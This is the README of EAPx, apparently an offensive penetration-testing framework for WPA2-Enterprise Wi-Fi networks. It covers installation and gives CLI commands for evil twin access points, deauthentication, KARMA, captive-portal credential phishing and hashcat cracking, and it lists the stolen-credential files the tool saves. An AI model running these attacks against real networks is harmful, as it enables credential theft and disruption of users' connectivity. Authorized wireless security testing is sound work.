# EAPx — WPA2-Enterprise Attack Framework

```
███████╗ █████╗ ██████╗ ██╗  ██╗
██╔════╝██╔══██╗██╔══██╗╚██╗██╔╝
█████╗  ███████║██████╔╝ ╚███╔╝
██╔══╝  ██╔══██║██╔═══╝  ██╔██╗
███████╗██║  ██║██║     ██╔╝ ██╗
╚══════╝╚═╝  ╚═╝╚═╝     ╚═╝  ╚═╝
```

**EAPx** is an all-in-one WPA2-Enterprise (802.1X/EAP) penetration testing framework built for authorized red-team engagements. It automates the full attack chain — from network discovery to credential capture and offline cracking.

> ⚠️ **Legal Disclaimer:** This tool is intended for **authorized security testing only**. Unauthorized use against networks you do not own or have explicit permission to test is **illegal**. The author assumes no liability for misuse.

---

## Features

| Module | Description |
|--------|-------------|
| **Scanner** | Discovers WPA2-Enterprise (MGT) networks via `airodump-ng` |
| **Evil Twin AP** | Spawns a rogue access point mimicking the target SSID with hostapd |
| **EAP Probe** | Fingerprints supported EAP methods (PEAP, TTLS, TLS, FAST, GTC, etc.) |
| **Deauth** | 802.11 deauthentication attack to force client reconnection |
| **Identity Harvester** | Passively captures EAP identity responses from the wire |
| **KARMA** | Auto-spawns APs for every probed SSID (KARMA attack) |
| **Hostile Portal** | Captive portal phishing page for credential harvesting |
| **AutoCrack** | Watches for captured hashes and auto-cracks with hashcat + rockyou |
| **Cert Wizard** | Generates fake CA + server certificates for the rogue RADIUS |
| **Reporter** | Generates a Markdown pentest report with risk rating |

---

## Installation

### Requirements

- **OS:** Kali Linux (recommended) or any Debian-based distro
- **Hardware:** Wireless adapter supporting monitor mode & packet injection
- **Python:** 3.10+

### Quick Install

```bash
git clone https://github.com/babySAMRAT/eapx.git
cd eapx
sudo bash install.sh
```

This will:
- Install system dependencies (`hostapd`, `aircrack-ng`, `hashcat`, `dnsmasq`, etc.)
- Install Python dependencies (`scapy`, `flask`, `netaddr`, `colorama`)
- Generate fake RADIUS certificates
- Decompress `rockyou.txt` wordlist

### Manual Install

```bash
sudo apt install -y hostapd aircrack-ng openssl iw net-tools \
  dnsmasq macchanger hashcat tmux python3 python3-pip \
  python3-scapy python3-flask python3-netaddr python3-colorama wordlists

pip3 install -r requirement.txt
python3 eapx.py setup
```

---

## Usage

### Interactive Menu

```bash
sudo python3 eapx.py menu
```

Guides you through all attack modes with prompts.

### CLI Mode

```bash
# Scan for enterprise networks
sudo python3 eapx.py scan -i wlan0mon -t 20

# Full auto attack (scan → deauth → evil twin → harvest → crack → report)
sudo python3 eapx.py attack -i wlan0mon --essid "CorpWiFi" --channel 6

# Deauth a specific AP
sudo python3 eapx.py deauth -i wlan0mon --bssid AA:BB:CC:DD:EE:FF --continuous

# Passive identity harvesting
sudo python3 eapx.py harvest -i wlan0mon -t 120

# KARMA attack
sudo python3 eapx.py karma -i wlan0mon

# Hostile captive portal
sudo python3 eapx.py portal -i wlan0mon --essid "FreeWiFi" --channel 1

# Crack captured hashes
sudo python3 eapx.py crack -f loot/hashes.txt -m 5600

# Generate report
sudo python3 eapx.py report --essid "CorpWiFi" --bssid AA:BB:CC:DD:EE:FF
```

### Attack Options

```
--no-deauth       Skip deauthentication
--no-clone-mac    Don't clone target AP's MAC
--no-boost        Don't increase TX power
--no-probe        Skip EAP method probing
--no-harvest      Skip identity harvesting
--no-autocrack    Disable auto-crack pipeline
--no-report       Skip report generation
--negotiate       EAP mode: balanced | gtc-downgrade | default
```

---

## Project Structure

```
eapx/
├── eapx.py              # Main entry point (CLI + interactive menu)
├── install.sh            # One-command installer for Kali
├── requirement.txt       # Python dependencies
├── .gitignore
├── modules/
│   ├── scanner.py        # WPA2-Enterprise network discovery
│   ├── rogue_ap.py       # Evil twin AP via hostapd
│   ├── eap_probe.py      # EAP method fingerprinting
│   ├── deauth.py         # 802.11 deauthentication
│   ├── identity.py       # EAP identity harvesting
│   ├── karma.py          # KARMA auto-AP attack
│   ├── hostile_portal.py # Captive portal credential phishing
│   ├── autocrack.py      # Hash watcher + hashcat cracker
│   └── cert_wizard.py    # Fake certificate generation
├── report/
│   └── reporter.py       # Pentest report generator
├── certs/                # Generated certificates (git-ignored)
└── loot/                 # Captured credentials (git-ignored)
```

---

## Output & Loot

All captured data is saved to `loot/`:

| File | Contents |
|------|----------|
| `identities.txt` | Harvested EAP usernames |
| `hashes.txt` | Captured NTLM/MSCHAPv2 hashes |
| `cracked_passwords.txt` | Cracked plaintext passwords |
| `ad_creds.txt` | Portal-captured domain credentials |

Reports are saved to `report/pentest_<ESSID>_<timestamp>.md`.

---

## Author

**Aryan Shetty** — [@babySAMRAT](https://github.com/babySAMRAT)

---

## License

This project is for **educational and authorized testing purposes only**.
